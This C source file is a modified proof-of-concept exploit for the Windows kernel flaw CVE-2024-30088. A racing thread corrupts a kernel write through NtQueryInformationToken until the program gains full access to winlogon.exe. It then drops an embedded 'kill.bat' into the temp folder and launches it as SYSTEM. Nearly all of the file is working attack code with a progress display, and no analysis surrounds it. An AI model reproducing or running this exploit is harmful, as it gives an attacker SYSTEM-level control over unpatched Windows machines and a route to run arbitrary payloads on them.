#include <Windows.h>
#include <stdio.h>
#include "ex.h"
#include "resource.h"

// Console color macros
#define CLR_DEFAULT "\033[0m"
#define CLR_RED     "\033[91m"
#define CLR_GREEN   "\033[92m"
#define CLR_YELLOW  "\033[93m"
#define CLR_BLUE    "\033[94m"
#define CLR_CYAN    "\033[96m"
#define CLR_WHITE   "\033[97m"
#define CLR_BOLD    "\033[1m"
#define CLR_GRAY    "\033[90m"

static void EnableANSIColors() {
	SetConsoleOutputCP(CP_UTF8);
	HANDLE hOut = GetStdHandle(STD_OUTPUT_HANDLE);
	DWORD dwMode = 0;
	GetConsoleMode(hOut, &dwMode);
	dwMode |= ENABLE_VIRTUAL_TERMINAL_PROCESSING;
	SetConsoleMode(hOut, dwMode);
}

static BOOL ExtractResourceToFile(int resId, const char* outPath) {
	HRSRC hRes = FindResourceA(NULL, MAKEINTRESOURCEA(resId), RT_RCDATA);
	if (!hRes) return FALSE;

	HGLOBAL hGlobal = LoadResource(NULL, hRes);
	if (!hGlobal) return FALSE;

	DWORD size = SizeofResource(NULL, hRes);
	LPVOID data = LockResource(hGlobal);
	if (!data || !size) return FALSE;

	HANDLE hFile = CreateFileA(outPath, GENERIC_WRITE, 0, NULL,
		CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hFile == INVALID_HANDLE_VALUE) return FALSE;

	DWORD written;
	BOOL ok = WriteFile(hFile, data, size, &written, NULL);
	CloseHandle(hFile);

	return ok && (written == size);
}


///
// Helper stuff for kernel R/W using Nt(Read/Write)VirtualMemory
//

typedef struct _MY_TOKEN_ACCESS_INFORMATION {
	PVOID SidHash;
	PVOID RestrictedSidHash;
	PVOID Privileges;
	LUID AuthenticationId;
	TOKEN_TYPE TokenType;
	SECURITY_IMPERSONATION_LEVEL ImpersonationLevel;
	TOKEN_MANDATORY_POLICY MandatoryPolicy;
	DWORD Flags;
	DWORD AppContainerNumber;
	PVOID PackageSid;
	PVOID CapabilitiesHash;
	PVOID TrustLevelSid;
	PVOID SecurityAttributes;
} MY_TOKEN_ACCESS_INFORMATION, *PMY_TOKEN_ACCESS_INFORMATION;

#define OFFSET_PID 0x440
#define OFFSET_PROCESS_LINKS 0x448
#define OFFSET_TOKEN 0x4b8
#define OFFSET_KPROCESS 0x220

typedef NTSTATUS(*pNtWriteVirtualMemory)(
	IN HANDLE               ProcessHandle,
	IN PVOID                BaseAddress,
	IN PVOID                Buffer,
	IN ULONG                NumberOfBytesToWrite,
	OUT PULONG              NumberOfBytesWritten OPTIONAL
	);

typedef NTSTATUS(*pNtReadVirtualMemory)(
	IN HANDLE               ProcessHandle,
	IN PVOID                BaseAddress,
	OUT PVOID               Buffer,
	IN ULONG                NumberOfBytesToRead,
	OUT PULONG              NumberOfBytesReaded OPTIONAL)
	;

typedef NTSTATUS NtQueryInformationToken(
	HANDLE                  TokenHandle,
	TOKEN_INFORMATION_CLASS TokenInformationClass,
	PVOID                   TokenInformation,
	ULONG                   TokenInformationLength,
	PULONG                  ReturnLength
);

typedef struct _AUTHZBASEP_SECURITY_ATTRIBUTES_INFORMATION
{
	ULONG SecurityAttributeCount;                                           //0x0
	struct _LIST_ENTRY SecurityAttributesList;                              //0x4
	ULONG WorkingSecurityAttributeCount;                                    //0xc
	struct _LIST_ENTRY WorkingSecurityAttributesList;                       //0x10
} AUTHZBASEP_SECURITY_ATTRIBUTES_INFORMATION, *PAUTHZBASEP_SECURITY_ATTRIBUTES_INFORMATION;

typedef struct _UNICODE_STRING {
	USHORT Length;
	USHORT MaximumLength;
	PWSTR  Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

//
// Global vars
//
NtQueryInformationToken* pQueryInfoToken = 0;
HANDLE hToken;
BYTE* TokenInfo = 0;
DWORD Infolen = 0x1000;
DWORD retlen = 0;
DWORD OffsetToName = 0;
BYTE* RaceAddr = 0;
ULONGLONG kTokenAddr = 0;

DWORD WINAPI RaceThread(LPVOID lpParam) {
	ULONGLONG value = kTokenAddr + 0x40 - 4;
	for (int i = 0; i < 0x10000; i++) {
		*(WORD*)(RaceAddr + 2) = 2;
		*(ULONGLONG*)(RaceAddr + 8) = value;
	}
	return 0;
}

int main() {
	HMODULE ntdll;
	NTSTATUS status;
	_AUTHZBASEP_SECURITY_ATTRIBUTES_INFORMATION* pSecurityAttributes;
	DWORD count;
	BYTE* Flink;
	HANDLE hWinLogon;
	HANDLE hKillProcess;
	ULONG pid;
	DWORD dwRaceCount;
	DWORD dwStartTick, dwNowTick, dwEndTick, totalSec, elapsed, attemptsPerSec;

	EnableANSIColors();

	printf("\n");
	printf(CLR_BOLD CLR_CYAN "  ╔══════════════════════════════════════════════════╗\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_CYAN "  ║   " CLR_WHITE "CVE-2024-30088 PoC - Modification By Zxi2233   " CLR_CYAN "║\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_CYAN "  ╚══════════════════════════════════════════════════╝\n" CLR_DEFAULT);
	printf("\n");

	ntdll = GetModuleHandleA("ntdll");
	if (!ntdll) {
		printf(CLR_RED "  [-] Failed to get ntdll handle\n" CLR_DEFAULT);
		goto exit_pause;
	}

	pQueryInfoToken = (NtQueryInformationToken*)GetProcAddress(ntdll, "NtQueryInformationToken");
	if (!pQueryInfoToken) {
		printf(CLR_RED "  [-] Failed to get NtQueryInformationToken address\n" CLR_DEFAULT);
		goto exit_pause;
	}
	printf(CLR_GRAY "  [*] NtQueryInformationToken" CLR_DEFAULT " @ " CLR_CYAN "0x%p\n" CLR_DEFAULT, pQueryInfoToken);

	if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ALL_ACCESS, &hToken)) {
		printf(CLR_RED "  [-] OpenProcessToken failed, error: %lu\n" CLR_DEFAULT, GetLastError());
		goto exit_pause;
	}
	kTokenAddr = (ULONGLONG)GetKernelPointerByHandle(hToken);
	printf(CLR_GRAY "  [*] hToken: " CLR_DEFAULT "0x%x" CLR_GRAY "  kTokenAddr: " CLR_DEFAULT CLR_CYAN "0x%p\n" CLR_DEFAULT, hToken, kTokenAddr);

	if (!kTokenAddr) {
		printf(CLR_RED "  [-] Failed to get kernel token address\n" CLR_DEFAULT);
		goto exit_pause;
	}

	TokenInfo = (BYTE*)VirtualAlloc(0, Infolen, MEM_COMMIT, PAGE_READWRITE);
	if (!TokenInfo) {
		printf(CLR_RED "  [-] VirtualAlloc failed\n" CLR_DEFAULT);
		goto exit_pause;
	}
	printf(CLR_GRAY "  [*] TokenInfo buffer @ " CLR_DEFAULT "0x%p" CLR_GRAY "  (0x%x bytes)\n" CLR_DEFAULT, TokenInfo, Infolen);

	printf(CLR_GRAY "  [*] Querying TokenInformationClass=22...\n" CLR_DEFAULT);
	status = pQueryInfoToken(hToken, (TOKEN_INFORMATION_CLASS)22, TokenInfo, Infolen, &retlen);

	if (status != 0) {
		printf(CLR_RED "  [-] NtQueryInformationToken failed: 0x%08X\n" CLR_DEFAULT, status);
		goto exit_pause;
	}
	printf(CLR_GREEN "  [+] status=0x%08X  retlen=0x%X\n" CLR_DEFAULT, status, retlen);

	{
		pSecurityAttributes =
			(_AUTHZBASEP_SECURITY_ATTRIBUTES_INFORMATION*)((MY_TOKEN_ACCESS_INFORMATION*)TokenInfo)->SecurityAttributes;
		if (!pSecurityAttributes) {
			printf(CLR_RED "  [-] SecurityAttributes is NULL\n" CLR_DEFAULT);
			goto exit_pause;
		}

		count = pSecurityAttributes->SecurityAttributeCount;
		if (!count) {
			printf(CLR_RED "  [-] SecurityAttributeCount is 0\n" CLR_DEFAULT);
			goto exit_pause;
		}

		Flink = (BYTE*)pSecurityAttributes->SecurityAttributesList.Flink;
		if (!Flink) {
			printf(CLR_RED "  [-] SecurityAttributesList.Flink is NULL\n" CLR_DEFAULT);
			goto exit_pause;
		}

		OffsetToName = Flink + 0x20 - TokenInfo;
		printf(CLR_GREEN "  [+] SecurityAttributeCount: %lu  Flink: 0x%p\n" CLR_DEFAULT, count, Flink);
		printf(CLR_GREEN "  [+] Target offset: 0x%X\n" CLR_DEFAULT, OffsetToName);
	}

	if (!OffsetToName) {
		printf(CLR_RED "  [-] OffsetToName is 0\n" CLR_DEFAULT);
		goto exit_pause;
	}

	RaceAddr = TokenInfo + OffsetToName;
	printf(CLR_GREEN "  [+] RaceAddr: " CLR_CYAN "0x%p\n" CLR_DEFAULT, RaceAddr);

	hWinLogon = INVALID_HANDLE_VALUE;
	pid = GetPidByName(L"winlogon.exe");
	if (!pid) {
		printf(CLR_RED "  [-] Failed to find winlogon.exe\n" CLR_DEFAULT);
		goto exit_pause;
	}
	printf("\n");
	printf(CLR_BOLD CLR_YELLOW "  ╔══════════════════════════════════════════════╗\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_YELLOW "  ║" CLR_GRAY "      Target: winlogon.exe (PID: %-5lu)       " CLR_YELLOW "║\n" CLR_DEFAULT, pid);
	printf(CLR_BOLD CLR_YELLOW "  ╚══════════════════════════════════════════════╝\n" CLR_DEFAULT);
	printf(CLR_GRAY "  Spinning..." CLR_DEFAULT);

	dwRaceCount = 0;
	dwStartTick = GetTickCount();

	while(1) {
		dwRaceCount++;
		dwNowTick = GetTickCount();

		const char* spinner = "|/-\\";
		elapsed = (dwNowTick - dwStartTick) / 1000;
		attemptsPerSec = elapsed > 0 ? dwRaceCount / elapsed : 0;

		if (dwRaceCount % 5 == 0) {
			printf("\r" CLR_CYAN "  [%c]" CLR_DEFAULT
				" Attempts: " CLR_YELLOW "%6lu" CLR_DEFAULT
				" | Elapsed: " CLR_BLUE "%3lus" CLR_DEFAULT
				" | Speed: " CLR_GREEN "%4lu/s" CLR_DEFAULT
				" ",
				spinner[dwRaceCount % 4], dwRaceCount, elapsed, attemptsPerSec);
		}

		HANDLE h = CreateThread(0, 0, (LPTHREAD_START_ROUTINE)RaceThread, 0, 0, 0);
		SetThreadPriority(h, THREAD_PRIORITY_TIME_CRITICAL);

		for (int i = 0; i < 5000; i++)
			pQueryInfoToken(hToken, (TOKEN_INFORMATION_CLASS)22, TokenInfo, Infolen, &retlen);

		WaitForSingleObject(h, INFINITE);

		hWinLogon = OpenProcess(PROCESS_ALL_ACCESS, 0, pid);
		if (hWinLogon)
			break;
	}

	dwEndTick = GetTickCount();
	totalSec = (dwEndTick - dwStartTick) / 1000;

	printf("\n\n");
	printf(CLR_BOLD CLR_GREEN "  ╔══════════════════════════════════════════════╗\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_GREEN "  ║" CLR_WHITE "           RACE WON! ^_^                  " CLR_GREEN "║\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_GREEN "  ║" CLR_GRAY "  Winlogon Handle: 0x%-22X" CLR_GREEN "║\n" CLR_DEFAULT, (DWORD)(DWORD_PTR)hWinLogon);
	printf(CLR_BOLD CLR_GREEN "  ║" CLR_GRAY "  Total Attempts: %-22lu" CLR_GREEN "║\n" CLR_DEFAULT, dwRaceCount);
	printf(CLR_BOLD CLR_GREEN "  ║" CLR_GRAY "  Time Elapsed:   %-3lus" CLR_GREEN "                     ║\n" CLR_DEFAULT, totalSec);
	printf(CLR_BOLD CLR_GREEN "  ╚══════════════════════════════════════════════╝\n" CLR_DEFAULT);
	printf("\n");
	printf(CLR_BOLD "  [*] Extracting kill.bat to %%TEMP%%...\n" CLR_DEFAULT);

	char szTempPath[MAX_PATH];
	char szBatPath[MAX_PATH];
	char szCmdLine[MAX_PATH + 64];
	hKillProcess = NULL;

	GetTempPathA(sizeof(szTempPath), szTempPath);
	snprintf(szBatPath, sizeof(szBatPath), "%skill.bat", szTempPath);

	if (!ExtractResourceToFile(IDR_KILLBAT, szBatPath)) {
		printf(CLR_RED "  [-] Failed to extract kill.bat\n" CLR_DEFAULT);
		goto exit_pause;
	}

	snprintf(szCmdLine, sizeof(szCmdLine), "C:\\Windows\\system32\\cmd.exe /c \"%s\"", szBatPath);
	printf(CLR_BOLD "  [*] Launching kill.bat as SYSTEM...\n" CLR_DEFAULT);

	CreateProcessFromHandle(hWinLogon, szCmdLine, &hKillProcess);

	if (hKillProcess) {
		WaitForSingleObject(hKillProcess, INFINITE);
		CloseHandle(hKillProcess);
	}

	printf(CLR_GRAY "  [*] Cleanup temp file...\n" CLR_DEFAULT);
	DeleteFileA(szBatPath);

	CloseHandle(hWinLogon);
	CloseHandle(hToken);

	return 0;

exit_pause:
	printf("\n");
	printf(CLR_BOLD CLR_RED "  ╔══════════════════════════════════════════════╗\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_RED "  ║" CLR_WHITE "             EXECUTION FAILED             " CLR_RED "║\n" CLR_DEFAULT);
	printf(CLR_BOLD CLR_RED "  ╚══════════════════════════════════════════════╝\n" CLR_DEFAULT);
	printf("\n");
	Sleep(4000);
	return -1;
}